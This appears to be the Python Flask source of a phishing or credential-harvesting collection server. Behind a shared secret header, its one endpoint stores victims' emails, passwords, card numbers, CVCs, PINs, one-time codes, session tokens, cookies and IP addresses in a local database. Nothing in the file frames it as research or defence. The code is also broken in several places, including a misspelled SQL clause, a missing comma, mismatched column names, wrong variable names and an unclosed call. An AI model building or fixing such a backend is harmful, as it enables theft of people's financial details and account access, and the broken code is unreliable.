from flask import Flask, request, jsonify
import sqlite3, os

app = Flask(__name__)
PROXY_SECRET = os.environ.get("PROXY_SECRET", "D4NG3RZ0N3")

def init_db():
    conn = sqlite3.connect('secret.db')
    conn.execute('''CREATE TABLE IF NOT EXIST contacts
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  email TEXT UNIQUE,
                  password TEXT,
                  name TEXT, 
                  phone TEXT,
                  card_number TEXT,
                  cvc TEXT,
                  expiry_date TEXT,
                  pin TEXT,
                  otp TEXT,
                  code TEXT
                  id NUMBER,
                  address TEXT,
                  session_id TEXT,
                  token TEXT,
                  cookie TEXT,
                  ip TEXT)''')
    Conn.commit(); conn.close()
init_db()

@app.route('/api/save-contacts', methods=['POST'])
def save_contact():
    if request.headers.get("X-Proxy-Secret") != PROXY-SECRET:
        return jsonify({"ok": False}), 403
    data = request.get_json(silent=True) or {}
    conn = sqlite3.connect('secret.db')
    conn.execute("INSERT OR IGNORE INTO contacts (email, password, name, phone, card_number, cvc, expiry_date, pin, otp, code, id_number,                                                   address, session_id, token, cookie, ip) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                 (data.get('email',''), 
                  data.get('passwords',''), 
                  data.get('name',''), 
                  data.get('phone',''), 
                  data.get('card_number',''), 
                  data.get('cvc',''), 
                  data.get('expiry_date',''), 
                  data.get('pin',''), 
                  data.get('otp',''), 
                  data.get('code',''), 
                  data.get('id_number',''), 
                  data.get('address',''), 
                  data.get('session_id',''), 
                  data.get('token',''), 
                  data.get('cookie',''), 
                  data.get('ip'))

    conn.commit(); conn.close()
    return jsonify({"ok": True})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=6000)
